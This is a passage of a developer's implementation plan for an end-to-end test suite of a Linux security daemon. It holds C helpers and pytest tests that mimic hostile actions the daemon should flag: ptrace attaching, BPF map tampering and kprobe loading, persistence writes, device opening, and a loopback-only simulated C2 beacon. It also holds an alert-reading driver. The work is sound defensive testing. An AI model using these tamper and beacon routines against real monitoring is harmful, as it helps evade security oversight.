    phnum = int.from_bytes(data[56:58], "little")
    for i in range(phnum):
        entry = phoff + i * phentsize
        if int.from_bytes(data[entry : entry + 4], "little") == PT_INTERP:
            return False
    return phnum > 0
```

- [ ] **Step 4: Run them and see them pass**

Run: `$PYTEST -p no:cacheprovider -p pytester -q tests/e2e/test_gauntlet_unit.py`
Expected: `20 passed`.

- [ ] **Step 5: Commit**

```bash
make check
git add tests/e2e/assets.py tests/e2e/gauntlet/src tests/e2e/test_gauntlet_unit.py
git commit -F - <<'MSG'
test(e2e): the gauntlet's helper protocol and exec loaders, built static (S5 §4.1-4.2)

Every helper announces its pid and the row's token first, prints a success
marker, or names the refused step and its errno with exit 3, so a row asserts
the effect and matches its alert by pid. marker, try_exec, and the memfd and
O_TMPFILE loaders keep the announced pid through their exec.

Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>
Claude-Session: https://claude.ai/code/session_017tTdANxhvEAWe4ixpoG1P2
MSG
```

---

## Task 8: Device, listener, write, ptrace and BPF attempts, and the simulated beacon

**Files:**
- Create: `tests/e2e/gauntlet/src/open_dev.c`, `listen_any.c`, `try_write.c`, `ptrace_attach.c`, `bpf_tamper.c`, `beacon.c`
- Modify: `tests/e2e/test_gauntlet_unit.py` (new tests at the end of the helpers section)

The rows: input-read and uinput-open (`open_dev`), user-listener (`listen_any`), persistence-write and the refusal sweep's writes (`try_write`: `create`; `open`, which opens for writing and writes nothing, so a guard that failed still changes nothing; `write`, for the daemon's move, refused at the write of its pid into another cgroup's `cgroup.procs`), ptrace-other and the sweep's attach to the daemon (`ptrace_attach`), the sweep's BPF cases (`bpf_tamper`). Helpers that succeed hold their object a second before exiting, so the daemon reads a live process. On the host the kernel's own checks answer (yama `ptrace_scope = 1`, `kernel.unprivileged_bpf_disabled`): the tests assert the protocol for both outcomes. S5 §0's simulated beacon: one TCP connect and close every 5 s ± 10 % from `/tmp`, nothing sent, read or run; it timestamps each attempt (CLOCK_MONOTONIC) in its own log, which the guest driver `beacon_report.py` (Task 11) reads.

- [ ] **Step 1: Write the failing tests**

In `tests/e2e/test_gauntlet_unit.py`, append to the helpers section:

```python
def test_open_dev_opens_holds_and_reports(built: Path, tmp_path: Path) -> None:
    proc = run_helper(built / "open_dev", "/dev/null", "rw", "g209-00000000")
    assert (proc.returncode, last_line(proc)) == (0, "GAUNTLET-OK g209-00000000")

    proc = run_helper(built / "open_dev", str(tmp_path / "none"), "r", "g209-00000000")
    assert (proc.returncode, last_line(proc)) == (3, "GAUNTLET-ERR open errno=2")

    assert run_helper(built / "open_dev", "/dev/null", "w", "g209-00000000").returncode == 2


def test_listen_any_listens_on_all_addresses_and_names_the_port(built: Path) -> None:
    proc = run_helper(built / "listen_any", "0", "g210-00000000")

    assert proc.returncode == 0
    assert int(re.search(r"^GAUNTLET port=(\d+)$", proc.stdout, re.M).group(1)) > 0
    assert last_line(proc) == "GAUNTLET-OK g210-00000000"


def test_try_write_creates_or_only_opens(built: Path, tmp_path: Path) -> None:
    target = tmp_path / "x.desktop"
    proc = run_helper(built / "try_write", "create", str(target), "g211-00000000")
    assert proc.returncode == 0 and target.exists()

    target.write_text("keep")
    proc = run_helper(built / "try_write", "open", str(target), "g400-00000000")
    assert proc.returncode == 0 and target.read_text() == "keep"  # opened, not truncated, not written

    proc = run_helper(built / "try_write", "open", str(tmp_path), "g400-00000000")
    assert (proc.returncode, last_line(proc)) == (3, "GAUNTLET-ERR open errno=21")


def test_try_write_writes_its_data_and_names_a_refused_write(built: Path, tmp_path: Path) -> None:
    target = tmp_path / "procs"
    target.write_text("")
    proc = run_helper(built / "try_write", "write", str(target), "g400-00000000", "4242")
    assert proc.returncode == 0 and target.read_text() == "4242"

    # /dev/full refuses every write (ENOSPC), as the daemon's move is refused at the write.
    proc = run_helper(built / "try_write", "write", "/dev/full", "g400-00000000", "4242")
    assert (proc.returncode, last_line(proc)) == (3, "GAUNTLET-ERR write errno=28")

    assert run_helper(built / "try_write", "write", str(target), "g400-00000000").returncode == 2


def test_ptrace_attach_follows_the_protocol(built: Path) -> None:
    # A sibling, not a descendant: with yama ptrace_scope 1 only root may attach.
    target = subprocess.Popen(["sleep", "30"])
    try:
        proc = run_helper(built / "ptrace_attach", str(target.pid), "g208-00000000")
    finally:
        target.kill()
        target.wait()

    assert (proc.returncode, last_line(proc)) in (
        (0, "GAUNTLET-OK g208-00000000"),
        (3, "GAUNTLET-ERR attach errno=1"),
    )


def test_bpf_tamper_follows_the_protocol(built: Path) -> None:
    # As a user every command is refused at its first step; as root map-ids lists every map
    # and prog-kprobe loads.
    proc = run_helper(built / "bpf_tamper", "prog-kprobe", "g400-00000000")
    assert (proc.returncode, last_line(proc)) in (
        (0, "GAUNTLET-OK g400-00000000"),
        (3, "GAUNTLET-ERR prog-load errno=1"),
    )

    proc = run_helper(built / "bpf_tamper", "map-ids", "g400-00000000")
    assert proc.returncode == 0 or last_line(proc) == "GAUNTLET-ERR next-id errno=1"

    proc = run_helper(built / "bpf_tamper", "obj-get", "/nonexistent/pin", "g400-00000000")
    assert proc.returncode == 3 and last_line(proc).startswith("GAUNTLET-ERR obj-get errno=")

    assert run_helper(built / "bpf_tamper", "nope", "g").returncode == 2


def test_the_beacon_connects_on_its_interval_and_logs_each_attempt(built: Path, tmp_path: Path) -> None:
    counter = AcceptCounter()
    log = tmp_path / "beacon.log"
    try:
        proc = run_helper(built / "beacon", "127.0.0.1", str(counter.port), "g213-00000000", str(log), "100", "5")
        wait_for(lambda: counter.accepted == 5)
    finally:
        counter.close()

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert re.fullmatch(r"GAUNTLET pid=\d+ token=g213-00000000", proc.stdout.splitlines()[0])
    lines = log.read_text().splitlines()
    assert re.fullmatch(r"# pid=\d+ token=g213-00000000", lines[0])
    attempts = [line.split() for line in lines[1:]]
    assert [a[0] for a in attempts] == ["1", "2", "3", "4", "5"]
    assert all(a[2] == "ok" for a in attempts)
    times = [int(a[1]) for a in attempts]
    gaps = [b - a for a, b in zip(times, times[1:])]
    assert all(85 <= gap <= 200 for gap in gaps), gaps  # 100 ms ± 10 %, plus scheduling


def test_a_refused_beacon_connect_is_logged_with_its_errno(built: Path, tmp_path: Path) -> None:
    counter = AcceptCounter()
    port = counter.port
    counter.close()
    log = tmp_path / "beacon.log"

    proc = run_helper(built / "beacon", "127.0.0.1", str(port), "g213-00000000", str(log), "50", "2")

    assert proc.returncode == 0
    assert [line.split()[2] for line in log.read_text().splitlines()[1:]] == ["errno=111", "errno=111"]
```

- [ ] **Step 2: Run them and see them fail**

Run: `$PYTEST -p no:cacheprovider -p pytester -q tests/e2e/test_gauntlet_unit.py -k 'open_dev or listen_any or try_write or ptrace or bpf_tamper or beacon'`
Expected: 8 failed with `FileNotFoundError` for the helpers not yet written (`helper_names()` does not list them).

- [ ] **Step 3: Write the helpers**

Create `tests/e2e/gauntlet/src/open_dev.c`:

```c
/* open_dev PATH r|rw TOKEN: open a device node, hold it a second (the daemon reads a live
 * process), close it: the input-read and uinput-open rows (core spec §14). */
#include <fcntl.h>
#include "gauntlet.h"

int main(int argc, char **argv)
{
	int flags, fd;

	if (argc != 4 || (strcmp(argv[2], "r") && strcmp(argv[2], "rw")))
		usage("open_dev PATH r|rw TOKEN");
	announce(argv[3]);
	flags = (strcmp(argv[2], "rw") ? O_RDONLY : O_RDWR) | O_CLOEXEC | O_NONBLOCK;
	fd = open(argv[1], flags);
	if (fd < 0)
		fail("open");
	ok(argv[3]);
	sleep(1);
	close(fd);
	return 0;
}
```

Create `tests/e2e/gauntlet/src/listen_any.c`:

```c
/* listen_any PORT TOKEN: listen on 0.0.0.0:PORT (0: any free port), name the port, hold it
 * a second, close: the user-listener row (core spec §14). */
#include <arpa/inet.h>
#include <netinet/in.h>
#include <sys/socket.h>
#include "gauntlet.h"

int main(int argc, char **argv)
{
	struct sockaddr_in a;
	socklen_t len = sizeof(a);
	int s;

	if (argc != 3)
		usage("listen_any PORT TOKEN");
	announce(argv[2]);
	s = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
	if (s < 0)
		fail("socket");
	memset(&a, 0, sizeof(a));
	a.sin_family = AF_INET;
	a.sin_port = htons((unsigned short)atoi(argv[1]));
	a.sin_addr.s_addr = htonl(INADDR_ANY);
	if (bind(s, (struct sockaddr *)&a, sizeof(a)) < 0)
		fail("bind");
	if (listen(s, 1) < 0)
		fail("listen");
	if (getsockname(s, (struct sockaddr *)&a, &len) < 0)
		fail("getsockname");
	printf("GAUNTLET port=%d\n", ntohs(a.sin_port));
	ok(argv[2]);
	sleep(1);
	close(s);
	return 0;
}
```

Create `tests/e2e/gauntlet/src/try_write.c`:

```c
/* try_write create|open PATH TOKEN | try_write write PATH TOKEN DATA:
 *   create  open(O_WRONLY|O_CREAT|O_TRUNC, 0644): the persistence-write row, and a create
 *           through a bind mount of a guarded directory
 *   open    open(O_WRONLY) and close at once, writing nothing: the alert store, the daemon's
 *           cgroup files, its oom_score_adj -- a guard that failed still changes nothing
 *   write   open(O_WRONLY), then write DATA: the daemon's pid into another cgroup's
 *           cgroup.procs, a move the guard refuses at the write (S5 §1.5) */
#include <fcntl.h>
#include "gauntlet.h"

int main(int argc, char **argv)
{
	size_t len;
	int fd;

	if (!((argc == 4 && (!strcmp(argv[1], "create") || !strcmp(argv[1], "open"))) ||
	      (argc == 5 && !strcmp(argv[1], "write"))))
		usage("try_write create|open PATH TOKEN | try_write write PATH TOKEN DATA");
	announce(argv[3]);
	if (!strcmp(argv[1], "create"))
		fd = open(argv[2], O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0644);
	else
		fd = open(argv[2], O_WRONLY | O_CLOEXEC);
	if (fd < 0)
		fail("open");
	if (argc == 5) {
		len = strlen(argv[4]);
		if (write(fd, argv[4], len) != (ssize_t)len)
			fail("write");
	}
	close(fd);
	ok(argv[3]);
	return 0;
}
```

Create `tests/e2e/gauntlet/src/ptrace_attach.c`:

```c
/* ptrace_attach PID TOKEN: PTRACE_ATTACH to PID, wait for its stop, detach: the
 * ptrace-other row (root, an unrelated process; core spec §14) and the refusal sweep's
 * attach to the daemon. */
#include <sys/ptrace.h>
#include <sys/types.h>
#include <sys/wait.h>
#include "gauntlet.h"

int main(int argc, char **argv)
{
	pid_t pid;

	if (argc != 3)
		usage("ptrace_attach PID TOKEN");
	announce(argv[2]);
	pid = (pid_t)atoi(argv[1]);
	if (ptrace(PTRACE_ATTACH, pid, NULL, NULL) < 0)
		fail("attach");
	if (waitpid(pid, NULL, __WALL) < 0)
		fail("waitpid");
	if (ptrace(PTRACE_DETACH, pid, NULL, NULL) < 0)
		fail("detach");
	ok(argv[2]);
	sleep(1);
	return 0;
}
```

Create `tests/e2e/gauntlet/src/bpf_tamper.c`:

```c
/* bpf_tamper map-ids TOKEN | obj-get PATH TOKEN | prog-kprobe TOKEN: root's attempts on
 * Sentinel's BPF objects and a kprobe load (S5 §1.2, core spec §14).
 *   map-ids      opens every map the kernel lists, by id: one line
 *                "GAUNTLET map id=<id> errno=<n>" each (0: opened), then GAUNTLET-OK.
 *                Root passes every kernel check, so an EPERM is the self-guard's.
 *   obj-get      BPF_OBJ_GET of a pinned object
 *   prog-kprobe  BPF_PROG_LOAD of a two-instruction kprobe program (r0 = 0; exit) */
#include <linux/bpf.h>
#include <stdint.h>
#include <sys/syscall.h>
#include "gauntlet.h"

static long sys_bpf(int cmd, union bpf_attr *a)
{
	return syscall(SYS_bpf, cmd, a, sizeof(*a));
}

static int map_ids(const char *token)
{
	union bpf_attr a;
	uint32_t id = 0;
	long fd;

	for (;;) {
		memset(&a, 0, sizeof(a));
		a.start_id = id;
		if (sys_bpf(BPF_MAP_GET_NEXT_ID, &a) < 0) {
			if (errno == ENOENT)
				break;
			fail("next-id");
		}
		id = a.next_id;
		memset(&a, 0, sizeof(a));
		a.map_id = id;
		fd = sys_bpf(BPF_MAP_GET_FD_BY_ID, &a);
		printf("GAUNTLET map id=%u errno=%d\n", id, fd < 0 ? errno : 0);
		if (fd >= 0)
			close((int)fd);
	}
	ok(token);
	return 0;
}

static int obj_get(const char *path, const char *token)
{
	union bpf_attr a;
	long fd;

	memset(&a, 0, sizeof(a));
	a.pathname = (uint64_t)(uintptr_t)path;
	fd = sys_bpf(BPF_OBJ_GET, &a);
	if (fd < 0)
		fail("obj-get");
	close((int)fd);
	ok(token);
	return 0;
}

static int prog_kprobe(const char *token)
{
	struct bpf_insn insn[2];
	union bpf_attr a;
	long fd;

	memset(insn, 0, sizeof(insn));
	insn[0].code = BPF_ALU64 | BPF_MOV | BPF_K;
	insn[1].code = BPF_JMP | BPF_EXIT;
	memset(&a, 0, sizeof(a));
	a.prog_type = BPF_PROG_TYPE_KPROBE;
	a.insn_cnt = 2;
	a.insns = (uint64_t)(uintptr_t)insn;
	a.license = (uint64_t)(uintptr_t)"GPL";
	fd = sys_bpf(BPF_PROG_LOAD, &a);
	if (fd < 0)
		fail("prog-load");
	close((int)fd);
	ok(token);
	return 0;
}

int main(int argc, char **argv)
{
	if (argc == 3 && !strcmp(argv[1], "map-ids")) {
		announce(argv[2]);
		return map_ids(argv[2]);
	}
	if (argc == 4 && !strcmp(argv[1], "obj-get")) {
		announce(argv[3]);
		return obj_get(argv[2], argv[3]);
	}
	if (argc == 3 && !strcmp(argv[1], "prog-kprobe")) {
		announce(argv[2]);
		return prog_kprobe(argv[2]);
	}
	usage("bpf_tamper map-ids TOKEN | obj-get PATH TOKEN | prog-kprobe TOKEN");
}
```

Create `tests/e2e/gauntlet/src/beacon.c`:

```c
/* beacon HOST PORT TOKEN LOG [INTERVAL_MS [COUNT]]: the simulated beacon (S5 §0, §4.3).
 *
 * Benign by construction: every INTERVAL_MS (default 5000) ± 10 % it opens one TCP
 * connection to HOST:PORT and closes it at once. It sends nothing, reads nothing and runs
 * nothing. The harness's listener counts the connections it accepts, and Sentinel sees a
 * periodic connect from an executable in /tmp, which is all exec-tmp and the beacon
 * detector need. COUNT (default 0) stops it after that many attempts; 0 runs until it is
 * stopped.
 *
 * LOG gets "# pid=<pid> token=<token>", then one line per attempt:
 * "<n> <CLOCK_MONOTONIC ms> ok" or "<n> <ms> errno=<e>" (drivers/beacon_report.py). */
#include <arpa/inet.h>
#include <netinet/in.h>
#include <sys/socket.h>
#include <sys/time.h>
#include <time.h>
#include "gauntlet.h"

static long long now_ms(void)
{
	struct timespec ts;

	clock_gettime(CLOCK_MONOTONIC, &ts);
	return (long long)ts.tv_sec * 1000 + ts.tv_nsec / 1000000;
}

/* One connection: connect, close. 0 or the errno. */
static int attempt(const struct sockaddr_in *to)
{
	struct timeval tv = { .tv_sec = 2, .tv_usec = 0 };
	int s = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
	int e = 0;

	if (s < 0)
		return errno;
	/* Linux bounds a blocking connect by SO_SNDTIMEO. */
	setsockopt(s, SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv));
	if (connect(s, (const struct sockaddr *)to, sizeof(*to)) < 0)
		e = errno;
	close(s);
	return e;
}

int main(int argc, char **argv)
{
	struct sockaddr_in to;
	long interval = 5000, count = 0;
	unsigned int seed;
	FILE *log;

	if (argc < 5 || argc > 7)
		usage("beacon HOST PORT TOKEN LOG [INTERVAL_MS [COUNT]]");
	if (argc >= 6)
		interval = atol(argv[5]);
	if (argc == 7)
		count = atol(argv[6]);
	memset(&to, 0, sizeof(to));
	to.sin_family = AF_INET;
	to.sin_port = htons((unsigned short)atoi(argv[2]));
	if (interval < 10 || inet_pton(AF_INET, argv[1], &to.sin_addr) != 1)
		usage("beacon HOST PORT TOKEN LOG [INTERVAL_MS [COUNT]] (HOST: IPv4, INTERVAL_MS >= 10)");
	log = fopen(argv[4], "a");
	if (!log)
		fail("log");
	announce(argv[3]);
	fprintf(log, "# pid=%d token=%s\n", (int)getpid(), argv[3]);
	fflush(log);
	seed = (unsigned int)getpid() ^ (unsigned int)now_ms();
	for (long n = 1; count == 0 || n <= count; n++) {
		long long t = now_ms();
		int e = attempt(&to);
		long long delay;
		struct timespec d;

		if (e)
			fprintf(log, "%ld %lld errno=%d\n", n, t, e);
		else
			fprintf(log, "%ld %lld ok\n", n, t);
		fflush(log);
		if (count && n == count)
			break;
		/* INTERVAL_MS x [0.9, 1.1] */
		delay = interval * 9 / 10 + rand_r(&seed) % (interval / 5 + 1);
		d.tv_sec = delay / 1000;
		d.tv_nsec = (delay % 1000) * 1000000;
		while (nanosleep(&d, &d) < 0 && errno == EINTR)
			;
	}
	fclose(log);
	return 0;
}
```

- [ ] **Step 4: Run them and see them pass**

Run: `$PYTEST -p no:cacheprovider -p pytester -q tests/e2e/test_gauntlet_unit.py`
Expected: `28 passed`.

- [ ] **Step 5: Commit**

```bash
make check
git add tests/e2e/gauntlet/src tests/e2e/test_gauntlet_unit.py
git commit -F - <<'MSG'
test(e2e): device, listener, write, ptrace and BPF helpers and the simulated beacon

try_write's open mode writes nothing, so a guard that failed still changes
nothing; its write mode carries the daemon's pid into another cgroup, a move
refused at the write. bpf_tamper opens every map by id: root passes every
kernel check, so an EPERM is the self-guard's. The beacon connects to the host
every 5 s +- 10 % and logs each attempt with its own clock (S5 §0).

Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>
Claude-Session: https://claude.ai/code/session_017tTdANxhvEAWe4ixpoG1P2
MSG
```

---
## Task 9: The alerts, read for the harness — `drivers/alerts.py`

**Files:**
- Create: `tests/e2e/gauntlet/drivers/alerts.py`
- Modify: `tests/e2e/test_gauntlet_unit.py` (imports; new section)

s4-v2 4.2: "Cursor and match. The hash of the last alert before the row; poll until the expected alert appears, settle, then check no other alert carried the row's token." Binding amendments 6 and 7: since §2.6 `ListAlerts` serves the whole store, so the driver asks `sentinel alerts --json` (a restart forgets nothing), narrows with `--since` (the cursor's timestamp minus 60 s: alerts are stamped when raised and may be stored a little out of time order), keeps what follows the cursor's hash in store order, and prints one compact line per alert. "This boot" is `ts ≥` the boot's start. It runs in the guest under `/usr/bin/python3 -I`; the tests run it here against a fake `sentinel` that serves a JSON file the way the daemon does.

- [ ] **Step 1: Write the failing tests**

In `tests/e2e/test_gauntlet_unit.py`, add `import importlib.util` and `import sys` to the plain imports (alphabetical), and append:

```python
# --- the guest drivers (gauntlet/drivers) ------------------------------------------------

DRIVERS = HERE / "gauntlet" / "drivers"


def run_driver(name: str, *args: str, env: dict[str, str] | None = None, timeout: float = 60) -> subprocess.CompletedProcess[str]:
    """A driver as the guest runs it: python3 -I <driver> ARGS."""
    return subprocess.run(
        [sys.executable, "-I", str(DRIVERS / name), *args], capture_output=True, text=True, timeout=timeout, env=env
    )


def load_driver(name: str):
    """A driver as a module, for its functions."""
    spec = importlib.util.spec_from_file_location(f"gauntlet_driver_{name.removesuffix('.py')}", DRIVERS / name)
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


# `sentinel alerts --json [--since TS] [--limit N]` as the daemon answers it: the store in
# order, ts >= since, the newest N; every call logged.
FAKE_SENTINEL = """
import json, os, sys
args = sys.argv[1:]
if os.environ.get("FAKE_SENTINEL_DOWN"):
    print("Error: cannot connect to /run/aios-sentinel/varlink: No such file or directory", file=sys.stderr)
    sys.exit(1)
assert args[:2] == ["alerts", "--json"], args
with open(os.environ["FAKE_SENTINEL_LOG"], "a") as f:
    f.write(" ".join(args) + "\\n")
alerts = json.load(open(os.environ["FAKE_SENTINEL_ALERTS"]))
opts = dict(zip(args[2::2], args[3::2]))
if "--since" in opts:
    alerts = [a for a in alerts if a["ts"] >= opts["--since"]]
if "--limit" in opts:
    alerts = alerts[-int(opts["--limit"]):]
print(json.dumps(alerts, indent=2))
"""


def stored(i: int, ts: str, rule: str, severity: str = "medium", **extra: object) -> dict:
    """An alert as `sentinel alerts --json` prints it, context and all."""
    return {
        "id": f"A{i}", "ts": ts, "rule": rule, "severity": severity, "action": "alert", "mode": "enforce",
        "outcome": "alerted", "event": {"on": "exec"}, "context": [{"pad": "x" * 200}],
        "ancestors": [{"pid": 1, "exe": "/usr/lib/systemd/systemd", "uid": 0}],
        "prev_hash": f"h{i - 1}", "hash": f"h{i}", **extra,
    }


@pytest.fixture
def cli(tmp_path: Path) -> Callable[[list[dict]], tuple[list[str], dict[str, str], Path]]:
    """A fake sentinel serving `alerts`: returns the driver's --cli args, its env, its call log."""

    def serve(alerts: list[dict]) -> tuple[list[str], dict[str, str], Path]:
        exe = tmp_path / "sentinel"
        exe.write_text(f"#!{sys.executable}\n{FAKE_SENTINEL}")
        exe.chmod(0o755)
        (tmp_path / "alerts.json").write_text(json.dumps(alerts))
        log = tmp_path / "calls.log"
        env = {**os.environ, "FAKE_SENTINEL_ALERTS": str(tmp_path / "alerts.json"), "FAKE_SENTINEL_LOG": str(log)}
        return ["--cli", str(exe)], env, log

    return serve


def lines(proc: subprocess.CompletedProcess[str]) -> list[dict]:
    return [json.loads(line) for line in proc.stdout.splitlines()]


def test_the_cursor_is_the_newest_alerts_hash_and_time(cli) -> None:
    args, env, log = cli([stored(1, "2026-12-04T12:00:00.000Z", "a"), stored(2, "2026-12-04T12:00:01.000Z", "b")])

    proc = run_driver("alerts.py", *args, "cursor", env=env)

    assert (proc.returncode, json.loads(proc.stdout)) == (0, {"hash": "h2", "ts": "2026-12-04T12:00:01.000Z"})
    assert log.read_text() == "alerts --json --limit 1\n"
    args, env, _ = cli([])
    assert json.loads(run_driver("alerts.py", *args, "cursor", env=env).stdout) == {
        "hash": "0" * 64, "ts": "1970-01-01T00:00:00.000Z"
    }


def test_after_asks_from_a_minute_before_and_prints_what_follows_compactly(cli) -> None:
    args, env, log = cli([
        stored(1, "2026-12-04T11:59:00.000Z", "module-load"),
        stored(2, "2026-12-04T12:00:00.000Z", "camera-open", "low"),
        # Raised after A2 but stamped a little earlier: a --since of A2's ts would miss it.
        stored(3, "2026-12-04T11:59:59.900Z", "exec-tmp", process={"pid": 42, "exe": "/tmp/x", "argv": "/tmp/x g203-ab", "uid": 1000}),
        stored(4, "2026-12-04T12:00:02.000Z", "exec-shm", "high"),
    ])

    proc = run_driver("alerts.py", *args, "after", "h2", "2026-12-04T12:00:00.000Z", env=env)

    alerts = lines(proc)
    assert [a["id"] for a in alerts] == ["A3", "A4"]
    assert all({"context", "ancestors", "prev_hash"}.isdisjoint(a) for a in alerts)
    assert alerts[0]["process"]["argv"] == "/tmp/x g203-ab" and alerts[0]["hash"] == "h3"
    assert log.read_text() == "alerts --json --since 2026-12-04T11:59:00.000Z\n"
    filtered = run_driver("alerts.py", *args, "after", "h2", "2026-12-04T12:00:00.000Z", "--rule", "exec-shm", env=env)
    assert [a["id"] for a in lines(filtered)] == ["A4"]
    everything = run_driver("alerts.py", *args, "after", "0" * 64, "1970-01-01T00:00:00.000Z", env=env)
    assert len(lines(everything)) == 4


def test_a_cursor_not_among_the_alerts_exits_3(cli) -> None:
    args, env, _ = cli([stored(1, "2026-12-04T12:00:00.000Z", "a")])

    proc = run_driver("alerts.py", *args, "after", "nope", "2026-12-04T12:00:00.000Z", env=env)

    assert proc.returncode == 3 and json.loads(proc.stdout)["error"] == "cursor not among the alerts"


def test_since_boot_keeps_this_boots_alerts_at_or_above_a_severity(cli, tmp_path: Path) -> None:
    stat = tmp_path / "stat"
    stat.write_text("cpu  1 2 3\nbtime 1796385600\nprocesses 9\n")  # 2026-12-04T12:00:00Z
    args, env, log = cli([
        stored(1, "2026-12-04T11:58:00.000Z", "module-load"),  # the boot before
        stored(2, "2026-12-04T12:00:05.000Z", "exe-on-root-gone", "low"),
        stored(3, "2026-12-04T12:00:06.000Z", "input-read", "high"),
    ])

    medium = run_driver("alerts.py", *args, "--stat", str(stat), "since-boot", "--min", "medium", env=env)
    every = run_driver("alerts.py", *args, "--stat", str(stat), "since-boot", env=env)

    assert [a["id"] for a in lines(medium)] == ["A3"]
    assert [a["id"] for a in lines(every)] == ["A2", "A3"]
    assert log.read_text().splitlines()[0] == "alerts --json --since 2026-12-04T12:00:00.000Z"


def test_window_keeps_the_alerts_between_two_times(cli, tmp_path: Path) -> None:
    stat = tmp_path / "stat"
    stat.write_text("btime 1796385600\n")
    args, env, _ = cli([
        stored(1, "2026-12-04T11:50:00.000Z", "exec-tmp"),  # before the reboot was asked for
        stored(2, "2026-12-04T11:55:00.000Z", "exe-on-root-gone", "low"),  # the shutdown
        stored(3, "2026-12-04T11:55:01.000Z", "module-load"),  # the shutdown
        stored(4, "2026-12-04T12:00:09.000Z", "module-load"),  # the next boot
    ])

    proc = run_driver(
        "alerts.py", *args, "--stat", str(stat), "window", "2026-12-04T11:54:00.000Z", "boot", "--min", "medium", env=env
    )

    assert [a["id"] for a in lines(proc)] == ["A3"]


def test_an_unreachable_daemon_fails_the_driver_with_its_message(cli) -> None:
    args, env, _ = cli([])

    proc = run_driver("alerts.py", *args, "cursor", env={**env, "FAKE_SENTINEL_DOWN": "1"})

    assert proc.returncode != 0 and "cannot connect" in proc.stderr


def test_the_drivers_times_are_the_daemons_format() -> None:
    alerts = load_driver("alerts.py")

    assert alerts.iso(1796385601.5) == "2026-12-04T12:00:01.500Z"
    assert alerts.minus("2026-12-04T12:00:00.000Z", 60) == "2026-12-04T11:59:00.000Z"
    assert alerts.minus("1970-01-01T00:00:00.000Z", 60) == "1970-01-01T00:00:00.000Z"
```

- [ ] **Step 2: Run them and see them fail**

Run: `$PYTEST -p no:cacheprovider -p pytester -q tests/e2e/test_gauntlet_unit.py -k 'cursor or after or since_boot or window or unreachable or format'`
Expected: 7 failed — `can't open file …/gauntlet/drivers/alerts.py` (exit 2, empty stdout) and `FileNotFoundError` in `load_driver`.

- [ ] **Step 3: Write the driver**

Create `tests/e2e/gauntlet/drivers/alerts.py`:

```python
"""Guest driver: Sentinel's alerts, read for the gauntlet (S5 §4.2).

ListAlerts serves the whole hash-chained store (S5 §2.6), so `sentinel alerts --json` is the
source and a daemon restart forgets nothing; --since narrows what the daemon sends. Output is
one compact JSON object per line with the fields rows match on: context, ancestors and
prev_hash are dropped to keep the serial console short.

    alerts.py cursor                         {"hash": H, "ts": T} of the newest alert
    alerts.py after HASH TS [--rule R]...    every alert after the one whose hash is HASH
    alerts.py since-boot [--min SEV]         every alert of this boot (ts >= /proc/stat btime)
    alerts.py window FROM TO [--min SEV]     every alert with FROM <= ts < TO; TO "boot" is
                                             this boot's start

`after` asks from a minute before TS: alerts are stamped when they are raised and may be
stored a little out of time order. It exits 3 when HASH is not among them. Run as
/usr/bin/python3 -I alerts.py.
"""

from __future__ import annotations

import argparse
import datetime as dt
import json
import subprocess
import sys
from pathlib import Path

ZERO = "0" * 64  # the cursor of an empty store: everything is after it
EPOCH = "1970-01-01T00:00:00.000Z"
MARGIN_S = 60
FIELDS = ("id", "ts", "rule", "severity", "action", "mode", "outcome", "message", "process", "event", "hash")
SEVERITY = {"info": 0, "low": 1, "medium": 2, "high": 3, "critical": 4}


def iso(epoch: float) -> str:
    """The daemon's timestamp format: UTC, to the millisecond."""
    t = dt.datetime.fromtimestamp(epoch, dt.UTC)
    return t.strftime("%Y-%m-%dT%H:%M:%S.") + f"{t.microsecond // 1000:03d}Z"


def ts_seconds(ts: str) -> float:
    return dt.datetime.fromisoformat(ts.replace("Z", "+00:00")).timestamp()


def minus(ts: str, seconds: float) -> str:
    return iso(max(0.0, ts_seconds(ts) - seconds))


def boot_time(stat: Path) -> float:
    for line in stat.read_text().splitlines():
        if line.startswith("btime "):
            return float(line.split()[1])
    raise SystemExit(f"no btime in {stat}")


def fetch(cli: str, *args: str) -> list[dict]:
    proc = subprocess.run([cli, "alerts", "--json", *args], capture_output=True, text=True)
    if proc.returncode != 0:
        raise SystemExit(f"{cli} alerts --json {' '.join(args)} exited {proc.returncode}: {proc.stderr.strip()}")
    return json.loads(proc.stdout or "[]")


def reduce(alert: dict) -> dict:
    return {k: alert[k] for k in FIELDS if k in alert}


def after(alerts: list[dict], cursor: str) -> list[dict] | None:
    if cursor == ZERO:
        return alerts
    for i, alert in enumerate(alerts):
        if alert.get("hash") == cursor:
            return alerts[i + 1 :]
    return None


def at_least(alerts: list[dict], minimum: str) -> list[dict]:
    floor = SEVERITY[minimum]
    return [a for a in alerts if SEVERITY.get(a.get("severity", ""), 0) >= floor]


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--cli", default="sentinel")
    parser.add_argument("--stat", type=Path, default=Path("/proc/stat"))
    sub = parser.add_subparsers(dest="cmd", required=True)
    sub.add_parser("cursor")
    after_cmd = sub.add_parser("after")
    after_cmd.add_argument("hash")
    after_cmd.add_argument("ts")
    after_cmd.add_argument("--rule", action="append", default=[])
    boot_cmd = sub.add_parser("since-boot")
    boot_cmd.add_argument("--min", default="info", choices=list(SEVERITY))
    window_cmd = sub.add_parser("window")
    window_cmd.add_argument("start")
    window_cmd.add_argument("end")
    window_cmd.add_argument("--min", default="info", choices=list(SEVERITY))
    args = parser.parse_args(argv)

    if args.cmd == "cursor":
        newest = fetch(args.cli, "--limit", "1")
        last = newest[-1] if newest else {"hash": ZERO, "ts": EPOCH}
        print(json.dumps({"hash": last["hash"], "ts": last["ts"]}))
        return 0
    if args.cmd == "after":
        out = after(fetch(args.cli, "--since", minus(args.ts, MARGIN_S)), args.hash)
        if out is None:
            print(json.dumps({"error": "cursor not among the alerts", "hash": args.hash, "ts": args.ts}))
            return 3
        if args.rule:
            out = [a for a in out if a.get("rule") in args.rule]
    elif args.cmd == "since-boot":
        out = at_least(fetch(args.cli, "--since", iso(boot_time(args.stat))), args.min)
    else:
        end = iso(boot_time(args.stat)) if args.end == "boot" else args.end
        out = [a for a in at_least(fetch(args.cli, "--since", args.start), args.min) if a["ts"] < end]
